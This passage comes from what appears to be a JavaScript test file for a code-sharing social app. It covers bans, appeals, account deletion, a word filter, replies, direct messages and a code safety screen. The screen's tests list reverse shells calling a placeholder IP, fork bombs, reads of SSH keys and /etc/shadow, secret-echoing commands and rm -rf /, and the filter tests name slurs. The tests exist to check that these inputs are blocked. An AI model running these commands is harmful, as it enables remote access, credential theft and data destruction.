      return {
        cols: USER_COLUMNS,
        rows: [userRowCells({ id: 1, username: "orparton", is_owner: 1 })],
      };
    }
    if (sql.startsWith("SELECT id, username, is_owner, is_mod")) {
      return {
        cols: ["id", "username", "is_owner", "is_mod"],
        rows: [
          [intCell(7), textCell("HexWitch"), intCell(0), intCell(0)],
        ],
      };
    }
    if (sql.startsWith("INSERT INTO banned_usernames")) return { write: true };
    if (sql.startsWith("DELETE")) return { write: true };
    return null;
  });
  try {
    const response = await banUser(LINK_ENV, {
      token: sessionToken(1),
      user_id: 7,
      reason: "harassment",
    });
    assert.equal(response.status, 200);

    const recorded = stub.writes.find((write) =>
      write.sql.includes("INSERT INTO banned_usernames"),
    );
    assert.ok(recorded, "the handle is recorded");
    assert.equal(recorded.args[0], "hexwitch");
    assert.equal(
      stub.writes.indexOf(recorded),
      0,
      "the ban lands before any delete",
    );
  } finally {
    stub.restore();
  }
});

// -------------------------------------------------------------- deleting

test("delete_account erases only the token owner and never bans the handle", async () => {
  const stored = await hashPasscode("secret1");
  const stub = tursoStub((sql) => {
    if (sql === "SELECT * FROM users WHERE id = ?") {
      return {
        cols: USER_COLUMNS,
        rows: [
          userRowCells({
            id: 7,
            username: "hexwitch",
            is_owner: 0,
            passcode_hash: stored,
          }),
        ],
      };
    }
    if (sql.startsWith("DELETE")) return { write: true };
    return null;
  });
  try {
    const response = await deleteAccount(LINK_ENV, {
      token: sessionToken(7),
      // a stolen token alone is not enough to erase the account
      passcode: "secret1",
      // a hostile client naming another row must be ignored
      user_id: 1,
      username: "orparton",
    });
    const data = await response.json();
    assert.equal(response.status, 200);
    assert.equal(data.deleted, 7);

    assert.equal(
      stub.writes.some((write) => write.sql.includes("banned_usernames")),
      false,
      "a deleted handle stays free to register again",
    );
    assert.deepEqual(
      stub.writes.map((write) => write.sql.match(/^DELETE FROM (\w+)/)[1]),
      [
        "post_yanks",
        "post_replies",
        "direct_messages",
        "friendships",
        "notifications",
        "post_bookmarks",
        "posts",
        "chat_messages",
        "users",
      ],
    );
    for (const write of stub.writes) {
      assert.ok(write.args.length > 0);
      assert.ok(
        write.args.every((value) => Number(value) === 7),
        `${write.sql} -> ${JSON.stringify(write.args)}`,
      );
    }
  } finally {
    stub.restore();
  }
});

test("delete_account refuses the [owner] account", async () => {
  const stub = tursoStub((sql) => {
    if (sql === "SELECT * FROM users WHERE id = ?") {
      return {
        cols: USER_COLUMNS,
        rows: [userRowCells({ id: 1, username: "orparton", is_owner: 1 })],
      };
    }
    return null;
  });
  try {
    const response = await deleteAccount(LINK_ENV, { token: sessionToken(1) });
    const data = await response.json();
    assert.equal(response.status, 403);
    assert.equal(data.error, "Owner account cannot be deleted from the client.");
    assert.equal(stub.writes.length, 0);
  } finally {
    stub.restore();
  }
});

test("delete_account rejects a missing session before any delete", async () => {
  const previous = globalThis.fetch;
  let touched = false;
  globalThis.fetch = async () => {
    touched = true;
    throw new Error("should not reach the network");
  };
  try {
    const response = await deleteAccount(LINK_ENV, { token: "forged" });
    const data = await response.json();
    assert.equal(response.status, 401);
    assert.equal(data.code, "auth");
    assert.equal(touched, false);
  } finally {
    globalThis.fetch = previous;
  }
});

test("unban_username is [owner]-only", async () => {
  const stub = tursoStub((sql) => {
    if (sql.includes("FROM users WHERE id = ?")) {
      return {
        cols: USER_COLUMNS,
        rows: [userRowCells({ id: 7, username: "hexwitch", is_owner: 0 })],
      };
    }
    return null;
  });
  try {
    const response = await unbanUsername(LINK_ENV, {
      token: sessionToken(7),
      username: "hexwitch",
    });
    const data = await response.json();
    assert.equal(response.status, 403);
    assert.equal(
      data.error,
      "only an [owner] or [mod] can unban a username",
    );
    assert.equal(stub.writes.length, 0);
  } finally {
    stub.restore();
  }
});

test("unban_username lifts the ban", async () => {
  const stub = tursoStub((sql) => {
    if (sql.includes("FROM users WHERE id = ?")) {
      return {
        cols: USER_COLUMNS,
        rows: [userRowCells({ id: 1, username: "orparton", is_owner: 1 })],
      };
    }
    if (sql.startsWith("SELECT banned_by FROM banned_usernames")) {
      return { cols: ["banned_by"], rows: [[textCell("mod")]] };
    }
    if (sql.startsWith("DELETE FROM banned_usernames")) {
      return { write: true, affected: 1 };
    }
    return null;
  });
  try {
    const response = await unbanUsername(LINK_ENV, {
      token: sessionToken(1),
      username: "@HexWitch",
    });
    const data = await response.json();
    assert.equal(response.status, 200);
    assert.equal(data.username, "hexwitch");
    assert.equal(stub.writes[0].args[0], "hexwitch");
  } finally {
    stub.restore();
  }
});

test("unban_username reports a handle that was never banned", async () => {
  const stub = tursoStub((sql) => {
    if (sql.includes("FROM users WHERE id = ?")) {
      return {
        cols: USER_COLUMNS,
        rows: [userRowCells({ id: 1, username: "orparton", is_owner: 1 })],
      };
    }
    if (sql.startsWith("DELETE FROM banned_usernames")) {
      return { write: true, affected: 0 };
    }
    return null;
  });
  try {
    const response = await unbanUsername(LINK_ENV, {
      token: sessionToken(1),
      username: "nobody",
    });
    assert.equal(response.status, 404);
  } finally {
    stub.restore();
  }
});

// ------------------------------------------------ wall opt-in & appeals

test("a ban stays off the wall unless the caller opts in", async () => {
  const stub = stubBanTarget({
    id: 3,
    username: "crt_kid",
    is_owner: 0,
    is_mod: 0,
  });
  try {
    await banUser(LINK_ENV, {
      token: sessionToken(7),
      user_id: 3,
      reason: "spam",
    });
    let recorded = stub.writes
      .filter((write) => write.sql.includes("INSERT INTO banned_usernames"))
      .pop();
    assert.equal(Number(recorded.args[3]), 0, "a quiet ban is the default");

    await banUser(LINK_ENV, {
      token: sessionToken(7),
      user_id: 3,
      reason: "spam",
      on_wall_of_shame: 1,
    });
    recorded = stub.writes
      .filter((write) => write.sql.includes("INSERT INTO banned_usernames"))
      .pop();
    assert.equal(Number(recorded.args[3]), 1);
  } finally {
    stub.restore();
  }
});

test("get_state publishes only wall-flagged bans", async () => {
  const stub = tursoStub(() => ({ cols: [], rows: [] }));
  try {
    await getState(LINK_ENV, {});
    const read = stub.reads.find((entry) =>
      entry.sql.includes("FROM banned_usernames"),
    );
    assert.ok(read, "the public wall query is issued");
    assert.match(read.sql, /on_wall_of_shame = 1/);
  } finally {
    stub.restore();
  }
});

test("an appeal needs a locked handle", async () => {
  const stub = tursoStub((sql) => {
    if (sql.startsWith("SELECT username, passcode_hash, github_id FROM banned_usernames")) {
      return { cols: ["username"], rows: [] };
    }
    return null;
  });
  try {
    const response = await submitAppeal(LINK_ENV, {
      username: "crt_kid",
      message: "let me back in",
    });
    const data = await response.json();
    assert.equal(response.status, 404);
    assert.equal(data.error, "that handle is not banned");
    assert.equal(stub.writes.length, 0);
  } finally {
    stub.restore();
  }
});

test("a handle may appeal only once", async () => {
  let pending = false;
  const messages = [];
  const hash = await hashPasscode("secret4");
  const stub = tursoStub((sql, args) => {
    if (sql.startsWith("SELECT username, passcode_hash, github_id FROM banned_usernames")) {
      return {
        cols: ["username", "passcode_hash", "github_id"],
        rows: [[textCell("badactor"), textCell(hash), nullCell()]],
      };
    }
    if (sql.startsWith("SELECT 1 FROM ban_appeals")) {
      return pending
        ? { cols: ["1"], rows: [[intCell(1)]] }
        : { cols: ["1"], rows: [] };
    }
    if (sql.startsWith("INSERT OR IGNORE INTO ban_appeals")) {
      messages.push(args[1]);
      pending = true;
      return { write: true };
    }
    return null;
  });
  try {
    let response = await submitAppeal(LINK_ENV, {
      username: "@BadActor",
      passcode: "secret4",
      message: "it was a mistake",
    });
    assert.equal(response.status, 200);

    response = await submitAppeal(LINK_ENV, {
      username: "badactor",
      passcode: "secret4",
      message: "please",
    });
    const data = await response.json();
    assert.equal(response.status, 409);
    assert.equal(data.error, "An appeal for this handle is already pending.");
    assert.deepEqual(messages, ["it was a mistake"]);
  } finally {
    stub.restore();
  }
});

test("an appeal must come from the handle's owner", async () => {
  const hash = await hashPasscode("secret4");
  const stub = tursoStub((sql) => {
    if (sql.startsWith("SELECT username, passcode_hash, github_id FROM banned_usernames")) {
      return {
        cols: ["username", "passcode_hash", "github_id"],
        rows: [[textCell("badactor"), textCell(hash), nullCell()]],
      };
    }
    if (sql.startsWith("SELECT 1 FROM ban_appeals")) {
      return { cols: ["1"], rows: [] };
    }
    if (sql.startsWith("INSERT OR IGNORE INTO ban_appeals")) {
      return { write: true };
    }
    return null;
  });
  try {
    // a stranger with no credential cannot speak for the banned handle
    let response = await submitAppeal(LINK_ENV, {
      username: "badactor",
      message: "let me back in",
    });
    assert.equal(response.status, 403);
    let data = await response.json();
    assert.equal(data.code, "auth");
    assert.match(data.error, /prove this handle is yours/);
    assert.equal(stub.writes.length, 0);

    // nor can somebody who guesses wrong
    response = await submitAppeal(LINK_ENV, {
      username: "badactor",
      passcode: "not-it",
      message: "let me back in",
    });
    assert.equal(response.status, 403);
    assert.equal(stub.writes.length, 0);

    // the real owner gets through
    response = await submitAppeal(LINK_ENV, {
      username: "badactor",
      passcode: "secret4",
      message: "let me back in",
    });
    assert.equal(response.status, 200);
    assert.equal(stub.writes.length, 1);
  } finally {
    stub.restore();
  }
});

test("an appeal is sanitized, capped and filtered", async () => {
  const hash = await hashPasscode("secret4");
  const stub = tursoStub((sql, args) => {
    if (sql.startsWith("SELECT username, passcode_hash, github_id FROM banned_usernames")) {
      return {
        cols: ["username", "passcode_hash", "github_id"],
        rows: [[textCell("badactor"), textCell(hash), nullCell()]],
      };
    }
    if (sql.startsWith("SELECT 1 FROM ban_appeals")) {
      return { cols: ["1"], rows: [] };
    }
    if (sql.startsWith("INSERT OR IGNORE INTO ban_appeals")) {
      return { write: true };
    }
    return null;
  });
  try {
    let response = await submitAppeal(LINK_ENV, {
      username: "badactor",
      passcode: "secret4",
      message: "\u001b[31mmisclicked\u001b[0m\n\tand sorry" + "x".repeat(400),
    });
    assert.equal(response.status, 200);
    const recorded = stub.writes.find((write) =>
      write.sql.includes("INTO ban_appeals"),
    );
    assert.match(recorded.args[1], /^misclicked and sorryx/);
    assert.ok(recorded.args[1].length <= 280);
    assert.ok(!recorded.args[1].includes("\u001b"));

    response = await submitAppeal(
      { ...LINK_ENV, ENAID_BLOCKED_TERMS: "badword" },
      { username: "badactor", passcode: "secret4", message: "you b4dw0rd" },
    );
    assert.equal(response.status, 400);
    assert.equal((await response.json()).code, "blocked");

    response = await submitAppeal(LINK_ENV, {
      username: "badactor",
      passcode: "secret4",
      message: "   ",
    });
    assert.equal(response.status, 400);
    assert.equal((await response.json()).error, "an appeal message is required");
  } finally {
    stub.restore();
  }
});

test("resolve_appeal dismisses the appeal but keeps the ban", async () => {
  const stub = stubModRows(
    { "7": { id: 7, username: "hexwitch", is_mod: 1 } },
    (sql) => {
      if (sql.startsWith("SELECT 1 FROM ban_appeals")) {
        return { cols: ["1"], rows: [[intCell(1)]] };
      }
      if (sql.startsWith("DELETE FROM ban_appeals")) return { write: true };
      return null;
    },
  );
  try {
    const response = await resolveAppeal(LINK_ENV, {
      token: sessionToken(7),
      username: "@badactor",
      approve: 0,
    });
    const data = await response.json();
    assert.equal(response.status, 200);
    assert.equal(data.approved, 0);
    assert.equal(stub.writes.length, 1);
    assert.match(stub.writes[0].sql, /DELETE FROM ban_appeals/);
  } finally {
    stub.restore();
  }
});

test("resolve_appeal approves a mod ban and lifts it", async () => {
  const stub = stubModRows(
    { "7": { id: 7, username: "hexwitch", is_mod: 1 } },
    (sql) => {
      if (sql.startsWith("SELECT 1 FROM ban_appeals")) {
        return { cols: ["1"], rows: [[intCell(1)]] };
      }
      if (sql.startsWith("SELECT banned_by FROM banned_usernames")) {
        return { cols: ["banned_by"], rows: [[textCell("mod")]] };
      }
      if (sql.startsWith("DELETE")) return { write: true, affected: 1 };
      return null;
    },
  );
  try {
    const response = await resolveAppeal(LINK_ENV, {
      token: sessionToken(7),
      username: "badactor",
      approve: 1,
    });
    const data = await response.json();
    assert.equal(response.status, 200);
    assert.equal(data.approved, 1);
    assert.deepEqual(
      stub.writes.map((write) => write.sql.match(/^DELETE FROM (\w+)/)[1]),
      ["banned_usernames", "ban_appeals"],
    );
  } finally {
    stub.restore();
  }
});

test("a [mod] cannot approve an owner ban", async () => {
  const stub = stubModRows(
    { "7": { id: 7, username: "hexwitch", is_mod: 1 } },
    (sql) => {
      if (sql.startsWith("SELECT 1 FROM ban_appeals")) {
        return { cols: ["1"], rows: [[intCell(1)]] };
      }
      if (sql.startsWith("SELECT banned_by FROM banned_usernames")) {
        return { cols: ["banned_by"], rows: [[textCell("owner")]] };
      }
      return null;
    },
  );
  try {
    const response = await resolveAppeal(LINK_ENV, {
      token: sessionToken(7),
      username: "badactor",
      approve: 1,
    });
    const data = await response.json();
    assert.equal(response.status, 403);
    assert.equal(data.error, "only an [owner] can lift an owner ban");
    assert.equal(stub.writes.length, 0);
  } finally {
    stub.restore();
  }
});

test("get_state carries the appeal queue to moderators only", async () => {
  const stub = stubModRows(
    {
      "1": { id: 1, username: "orparton", is_owner: 1 },
      "2": { id: 2, username: "crt_kid" },
    },
    (sql) => {
      if (sql.startsWith("SELECT username, message, created_at FROM ban_appeals")) {
        return {
          cols: ["username", "message", "created_at"],
          rows: [[textCell("badactor"), textCell("sorry"), textCell("2026-01-01 10:00")]],
        };
      }
      return null;
    },
  );
  try {
    let data = await (await getState(LINK_ENV, { token: sessionToken(1) })).json();
    assert.deepEqual(data.ban_appeals, [
      { username: "badactor", message: "sorry", created_at: "2026-01-01 10:00" },
    ]);

    data = await (await getState(LINK_ENV, { token: sessionToken(2) })).json();
    assert.equal(data.ban_appeals, undefined);
  } finally {
    stub.restore();
  }
});

// ------------------------------------------------------ content filter

test("leetspeak and separator obfuscation fold to the same term", async () => {
  assert.equal(normalizeForFilter("B@d-W0rd"), "badword");
  assert.equal(normalizeForFilter("b4dw0rd"), "badword");
  assert.equal(normalizeForFilter("$h1t"), "shit");

  const stub = stubWordLists();
  try {
    const env = { ENAID_BLOCKED_TERMS: "badword" };
    assert.ok(await hasBlockedContent(env, "you b4dw0rd"));
    assert.ok(await hasBlockedContent(env, "b@d-w0rd"));
    assert.ok(await hasBlockedContent(env, "BADWORD"));
    assert.ok(!(await hasBlockedContent(env, "a good word")));
  } finally {
    stub.restore();
  }
});

test("the blanket list blocks a term anywhere in the folded text", async () => {
  const stub = stubWordLists({ blanket: ["badword"] });
  try {
    assert.ok(await hasBlockedContent({}, "you b4dw0rd"));
    assert.ok(await hasBlockedContent({}, "b@d-w0rd"));
    assert.ok(await hasBlockedContent({}, "BADWORD"));
    assert.ok(!(await hasBlockedContent({}, "a good word")));
  } finally {
    stub.restore();
  }
});

test("the standalone list only blocks a whole word", async () => {
  const stub = stubWordLists({ standalone: ["rape", "nig"] });
  try {
    // the famous false positives: grape contains rape, night contains nig
    assert.ok(!(await hasBlockedContent({}, "a grape harvest at night")));
    assert.ok(!(await hasBlockedContent({}, "night grape")));
    assert.ok(!(await hasBlockedContent({}, "grapes and nights")));
    assert.ok(await hasBlockedContent({}, "grape, rape, night"));
    assert.ok(await hasBlockedContent({}, "!!rape!!"));
    assert.ok(await hasBlockedContent({}, "r4pe"));
  } finally {
    stub.restore();
  }
});

test("a term in both lists is matched only as a whole word", async () => {
  // both curated lists ship `nig`, which must not flag `night`
  const stub = stubWordLists({ blanket: ["nig", "badword"], standalone: ["nig"] });
  try {
    assert.ok(!(await hasBlockedContent({}, "a long night")));
    assert.ok(!(await hasBlockedContent({}, "nignog")));
    assert.ok(await hasBlockedContent({}, "nig"));
    assert.ok(await hasBlockedContent({}, "you nig!"));
    // a blanket-only term still matches anywhere
    assert.ok(await hasBlockedContent({}, "a badwordish thing"));
  } finally {
    stub.restore();
  }
});

test("no word list is stored in the repository", async () => {
  const stub = stubWordLists();
  try {
    assert.ok(!(await hasBlockedContent({}, "bastard")));
  } finally {
    stub.restore();
  }
});

test("env terms merge into the blanket tier", async () => {
  const stub = stubWordLists({ blanket: [], standalone: [] });
  try {
    const env = { ENAID_BLOCKED_TERMS: "wibble,wobble" };
    assert.ok(await hasBlockedContent(env, "a w1bble moment"));
    assert.ok(await hasBlockedContent(env, "wobble"));
    assert.ok(!(await hasBlockedContent(env, "a good word")));
  } finally {
    stub.restore();
  }
});

test("the lists are fetched once and reused from isolate memory", async () => {
  const stub = stubWordLists({ blanket: ["badword"], standalone: ["rape"] });
  try {
    assert.ok(await hasBlockedContent({}, "b4dw0rd"));
    assert.ok(await hasBlockedContent({}, "rape"));
    assert.ok(!(await hasBlockedContent({}, "clean")));
    assert.equal(stub.calls.length, 2);
  } finally {
    stub.restore();
  }
});

test("an unreachable list source fails open", async () => {
  const stub = stubWordLists({ fail: true });
  try {
    assert.ok(!(await hasBlockedContent({}, "b4dw0rd")));
    // the operator's own terms keep applying
    assert.ok(await hasBlockedContent({ ENAID_BLOCKED_TERMS: "badword" }, "b4dw0rd"));
  } finally {
    stub.restore();
  }
});

test("the code safety screen names every attack family", () => {
  const payloads = [
    ":(){ :|:& };:",
    "bomb(){ bomb|bomb& };bomb",
    "while True:\n    os.fork()",
    "for (;;) { fork(); }",
    "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1",
    "nc -e /bin/sh 203.0.113.9 4444",
    "socat TCP:203.0.113.9:4444 EXEC:/bin/sh",
    "import socket\ns=socket.socket()\ns.connect((h,p))\nos.dup2(s.fileno(),0)",
    "cat ~/.ssh/id_rsa",
    "cat /etc/shadow",
    "cat .wrangler/config/default.toml",
    "echo $TURSO_AUTH_TOKEN",
    "echo $ENAID_SESSION_SECRET",
    "echo aGk= | base64 -d | sh",
    "exec(base64.b64decode(payload))",
    "eval(atob(payload))",
    "rm -rf / --no-preserve-root",
  ];
  for (const payload of payloads) {
    assert.equal(unsafeProgramCode(payload), true, `not screened: ${payload}`);
  }
});

test("ordinary programs pass the code safety screen", () => {
  const safe = [
    "print('hello world')",
    "const xs = [1,2,3].map((n) => n * 2);",
    "fn main() { println!(\"hi\"); }",
    "import socket\ns = socket.socket()\ns.bind((\"localhost\", 0))",
    "rm -rf ./build && cargo build",
    "const encoded = Buffer.from('hi').toString('base64')",
  ];
  for (const payload of safe) {
    assert.equal(unsafeProgramCode(payload), false, `false positive: ${payload}`);
  }
});

test("create_post refuses attack code without writing a post", async () => {
  const stub = sharedStateStub();
  try {
    for (const payload of [
      ":(){ :|:& };:",
      "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1",
      "cat ~/.ssh/id_rsa",
      "echo aGk= | base64 -d | sh",
    ]) {
      const response = await createPost(LINK_ENV, {
        token: sessionToken(2),
        caption: "snippet",
        code_snippet: payload,
        language: "python",
      });
      const data = await response.json();
      assert.equal(response.status, 400);
      assert.equal(data.error, "Post rejected by code safety filter.");
      assert.equal(data.code, "unsafe_code");
    }
    assert.equal(
      stub.writes.filter((entry) => entry.sql.includes("INSERT INTO posts"))
        .length,
      0,
      "a rejected post is never written",
    );
  } finally {
    stub.restore();
  }
});

test("ascii and random posts are not screened as programs", async () => {
  const stub = sharedStateStub();
  try {
    const response = await createPost(LINK_ENV, {
      token: sessionToken(2),
      caption: "art about shells",
      code_snippet: ":(){ :|:& };:  // just text art",
      language: "ascii",
    });
    assert.equal(response.status, 200);
  } finally {
    stub.restore();
  }
});

test("a blocked handle is refused with the clean message", async () => {
  const stub = tursoStub(() => ({ cols: ["username"], rows: [] }));
  try {
    const response = await loginOrRegister(
      { ...LINK_ENV, ENAID_BLOCKED_TERMS: "badword" },
      { username: "b4dw0rd", passcode: "secret1" },
    );
    const data = await response.json();
    assert.equal(response.status, 400);
    assert.equal(data.code, "blocked");
    assert.equal(data.error, "Submission blocked by content filter.");
    assert.equal(stub.writes.length, 0);
  } finally {
    stub.restore();
  }
});

// ------------------------------------------------------------- post replies

const meRow = (fields = {}) => ({
  cols: USER_COLUMNS,
  rows: [userRowCells({ id: 1, username: "hexwitch", ...fields })],
});

test("create_reply sanitizes and attaches a comment", async () => {
  const stub = tursoStub((sql) => {
    if (sql === "SELECT * FROM users WHERE id = ?") return meRow();
    if (sql.includes("FROM posts WHERE id = ?")) {
      // id + author: a reply alerts the post's author
      return { cols: ["id", "user_id"], rows: [[intCell(9), intCell(2)]] };
    }
    if (sql.startsWith("INSERT INTO post_replies")) return { write: true };
    if (sql.includes("FROM post_replies r JOIN users")) {
      return {
        cols: ["id", "post_id", "user_id", "body", "username"],
        rows: [
          [
            intCell(4),
            intCell(9),
            intCell(1),
            textCell("nice bucket"),
            textCell("hexwitch"),
          ],
        ],
      };
    }
    return null;
  });
  try {
    const response = await createReply(LINK_ENV, {
      token: sessionToken(1),
      post_id: 9,
      body: "\x1b[31mnice\x1b[0m bucket",
    });
    const data = await response.json();
    assert.equal(response.status, 200);
    assert.equal(data.reply.body, "nice bucket");
    const write = stub.writes.find((entry) =>
      entry.sql.startsWith("INSERT INTO post_replies"),
    );
    assert.ok(write);
    assert.equal(write.args[2], "nice bucket");
  } finally {
    stub.restore();
  }
});

test("create_reply refuses filtered text before writing", async () => {
  const stub = tursoStub((sql) => {
    if (sql === "SELECT * FROM users WHERE id = ?") return meRow();
    if (sql.includes("FROM posts WHERE id = ?")) {
      // id + author: a reply alerts the post's author
      return { cols: ["id", "user_id"], rows: [[intCell(9), intCell(2)]] };
    }
    return null;
  });
  clearWordListCache();
  try {
    const response = await createReply(
      { ...LINK_ENV, ENAID_BLOCKED_TERMS: "meanie" },
      { token: sessionToken(1), post_id: 9, body: "hey m3anie" },
    );
    const data = await response.json();
    assert.equal(response.status, 400);
    assert.equal(data.code, "blocked");
    assert.equal(stub.writes.length, 0);
  } finally {
    clearWordListCache();
    stub.restore();
  }
});

test("create_reply rejects an empty or oversized body", async () => {
  const stub = tursoStub((sql) =>
    sql === "SELECT * FROM users WHERE id = ?" ? meRow() : null,
  );
  try {
    const empty = await createReply(LINK_ENV, {
      token: sessionToken(1),
      post_id: 9,
      body: "   ",
    });
    assert.equal(empty.status, 400);
    const huge = await createReply(LINK_ENV, {
      token: sessionToken(1),
      post_id: 9,
      body: "x".repeat(501),
    });
    assert.equal(huge.status, 400);
    assert.equal(stub.writes.length, 0);
  } finally {
    stub.restore();
  }
});

test("delete_reply is limited to the author or an [owner]", async () => {
  let me = 2;
  const stub = tursoStub((sql) => {
    if (sql === "SELECT * FROM users WHERE id = ?") {
      return {
        cols: USER_COLUMNS,
        rows: [userRowCells({ id: me, username: "hexwitch", is_owner: 0 })],
      };
    }
    if (sql.startsWith("SELECT id, user_id FROM post_replies")) {
      return { cols: ["id", "user_id"], rows: [[intCell(5), intCell(1)]] };
    }
    if (sql.startsWith("DELETE FROM post_replies")) return { write: true };
    return null;
  });
  try {
    const denied = await deleteReply(LINK_ENV, {
      token: sessionToken(2),
      reply_id: 5,
    });
    assert.equal(denied.status, 403);
    assert.equal(stub.writes.length, 0);

    me = 1;
    const allowed = await deleteReply(LINK_ENV, {
      token: sessionToken(1),
      reply_id: 5,
    });
    assert.equal(allowed.status, 200);
    assert.ok(
      stub.writes.some((entry) => entry.sql.startsWith("DELETE FROM post_replies")),
    );
  } finally {
    stub.restore();
  }
});

// -------------------------------------------------------- direct messages

test("send_dm resolves a handle and stores an unread message", async () => {
  const stub = tursoStub((sql) => {
    if (sql === "SELECT * FROM users WHERE id = ?") return meRow();
    if (sql.includes("FROM users WHERE username = ?")) {
      return { cols: ["id"], rows: [[intCell(2)]] };
    }
    if (sql.startsWith("INSERT INTO direct_messages")) {
      return { write: true, affected: 1 };
    }
    return null;
  });
  try {
    const response = await sendDm(LINK_ENV, {
      token: sessionToken(1),
      username: "@crt_kid",
      body: "hello there",
    });
    const data = await response.json();
    assert.equal(response.status, 200);
    assert.equal(data.recipient_id, 2);
    const write = stub.writes.find((entry) =>
      entry.sql.startsWith("INSERT INTO direct_messages"),
    );
    assert.ok(write);
    assert.deepEqual(write.args.slice(0, 3), ["1", "2", "hello there"]);
  } finally {
    stub.restore();
  }
});

test("send_dm refuses a self-message and filtered text", async () => {
  const stub = tursoStub((sql) => {
    if (sql === "SELECT * FROM users WHERE id = ?") return meRow();
    if (sql.includes("FROM users WHERE username = ?")) {
      return { cols: ["id"], rows: [[intCell(2)]] };
    }
    return null;
  });
  clearWordListCache();
  try {
    const self = await sendDm(LINK_ENV, {
      token: sessionToken(1),
      recipient_id: 1,
      body: "hi me",
    });
    assert.equal(self.status, 400);

    const blocked = await sendDm(
      { ...LINK_ENV, ENAID_BLOCKED_TERMS: "meanie" },
      { token: sessionToken(1), username: "crt_kid", body: "hey meanie" },
    );
    assert.equal(blocked.status, 400);
    assert.equal((await blocked.json()).code, "blocked");
    assert.equal(stub.writes.length, 0);
  } finally {
    clearWordListCache();
    stub.restore();
  }
});

test("mark_dms_read reports how many messages it flipped", async () => {
  const stub = tursoStub((sql) => {
    if (sql === "SELECT * FROM users WHERE id = ?") return meRow();
    if (sql.startsWith("UPDATE direct_messages SET is_read = 1")) {
      return { write: true, affected: 3 };
    }
    return null;
  });
  try {
    const response = await markDmsRead(LINK_ENV, { token: sessionToken(1) });
    const data = await response.json();
    assert.equal(response.status, 200);
    assert.equal(data.marked, 3);
  } finally {
    stub.restore();
  }
});

test("get_state attaches replies, conversations and the owner ban list", async () => {
  const stub = tursoStub((sql) => {
    if (sql === "SELECT * FROM users WHERE id = ?") {
      return meRow({ is_owner: 1, username: "orparton" });
    }
    if (sql.includes("FROM users ORDER BY username")) {
      return {
        cols: USER_COLUMNS,
        rows: [
          userRowCells({ id: 1, username: "orparton", is_owner: 1 }),
          userRowCells({ id: 2, username: "crt_kid" }),
        ],
      };
    }
    if (sql.includes("FROM posts ORDER BY")) {
      return {
        cols: ["id", "user_id", "caption", "code_snippet", "language", "created_at"],
        rows: [
          [
            intCell(9),
            intCell(2),
            textCell("token bucket"),
            textCell("pub struct Bucket;"),
            textCell("rust"),
            textCell("2026-01-01 10:00"),
          ],
        ],
      };
    }
    if (sql.includes("FROM post_replies r JOIN users")) {
      return {
        cols: ["id", "post_id", "user_id", "body", "created_at", "username"],
        rows: [
          [
            intCell(4),
            intCell(9),
            intCell(2),
            textCell("nice"),
            textCell("2026-01-01 10:05"),
            textCell("crt_kid"),
          ],
        ],
      };
    }
    if (sql.includes("FROM direct_messages")) {
      return {
        cols: ["id", "sender_id", "recipient_id", "body", "is_read", "created_at"],
        rows: [
          [
            intCell(1),
            intCell(2),
            intCell(1),
            textCell("ping"),
            intCell(0),
            textCell("2026-01-01 10:06"),
          ],
          [
            intCell(2),
            intCell(1),
            intCell(2),
            textCell("pong"),
            intCell(1),
            textCell("2026-01-01 10:07"),
          ],
        ],
      };
    }
    if (sql.includes("FROM banned_usernames")) {
      return { cols: ["username"], rows: [[textCell("hexwitch")]] };
    }
    return { cols: [], rows: [] };
  });
  try {
    const response = await getState(LINK_ENV, { token: sessionToken(1) });
    const data = await response.json();
    assert.equal(response.status, 200);
    assert.equal(data.posts[0].reply_count, 1);
    assert.equal(data.posts[0].replies[0].body, "nice");
    assert.equal(data.dm_conversations[0].peer_id, 2);
    assert.equal(data.dm_conversations[0].username, "crt_kid");
    assert.equal(data.dm_conversations[0].unread, 1);
    assert.equal(data.unread_dm_count, 1);
    assert.deepEqual(data.banned_usernames, ["hexwitch"]);
  } finally {
    stub.restore();
  }
});

test("get_state publishes the public Wall of Shame, newest first", async () => {
  const stub = tursoStub((sql) => {
    if (
      sql.startsWith(
        "SELECT username, reason, banned_at FROM banned_usernames",
      )
    ) {
      return {
        cols: ["username", "reason", "banned_at"],
        rows: [
          [
            textCell("badactor"),
            textCell("posted fork bomb"),
            textCell("2026-01-02 09:00:00"),
          ],
          // a legacy row from before reasons existed
          [textCell("hexwitch"), textCell(null), textCell("2026-01-01 09:00:00")],
        ],
      };
    }
    return null;
  });
  try {
    const response = await getState(LINK_ENV, {});
    const data = await response.json();
    assert.equal(response.status, 200);
    assert.deepEqual(data.banned_users, [
      {
        username: "badactor",
        reason: "posted fork bomb",
        banned_at: "2026-01-02 09:00:00",
      },
      {
        username: "hexwitch",
        reason: "violated rules",
        banned_at: "2026-01-01 09:00:00",
      },
    ]);
  } finally {
    stub.restore();
  }
});

// ------------------------------------------------------------ red team

const LEGACY_HASH =
  "sha256$aabbccdd$f7ac917f3a7a4c76d1f8ac993c64cd6b6933d0d2ab6962afc16a037e1fbd1ed3";
const PBKDF2_VECTOR =
  "pbkdf2_sha256$30000$00112233445566778899aabbccddeeff$dec6637432b6aa4be232d6d0389b6cd1c850e373b3e02893ae58efdb0eedb79e";

test("get_state reads only the caller's DMs and counts only their unread", async () => {
  const stub = tursoStub((sql, args) => {
    if (sql === "SELECT * FROM users WHERE id = ?") {
      return meRow({ id: 2, username: "alice" });
    }
    if (sql.includes("FROM users ORDER BY")) {
      return {
        cols: USER_COLUMNS,
        rows: [
          userRowCells({ id: 2, username: "alice" }),
          userRowCells({ id: 3, username: "bob" }),
        ],
      };
    }
    if (sql.includes("FROM direct_messages")) {
      return {
        cols: ["id", "sender_id", "recipient_id", "body", "is_read", "created_at"],
        rows: [
          [
            intCell(1),
            intCell(3),
            intCell(2),
            textCell("for alice"),
            intCell(0),
            textCell("2026-01-01 10:00"),
          ],
          [
            intCell(2),
            intCell(2),
            intCell(3),
            textCell("from alice"),
            intCell(1),
            textCell("2026-01-01 10:01"),
          ],
        ],
      };
    }
    return null;
  });
  try {
    const response = await getState(LINK_ENV, { token: sessionToken(2) });
    const data = await response.json();
    const read = stub.reads.find((entry) => entry.sql.includes("FROM direct_messages"));
    assert.ok(read, "the inbox query ran");
    assert.match(read.sql, /WHERE sender_id = \? OR recipient_id = \?/);
    assert.deepEqual(read.args, ["2", "2"]);
    assert.equal(data.unread_dm_count, 1);
    assert.equal(data.dm_conversations.length, 1);
    assert.equal(data.dm_conversations[0].peer_id, 3);
    assert.deepEqual(
      data.dm_conversations[0].messages.map((message) => message.body),
      ["for alice", "from alice"],
    );
  } finally {
    stub.restore();
  }
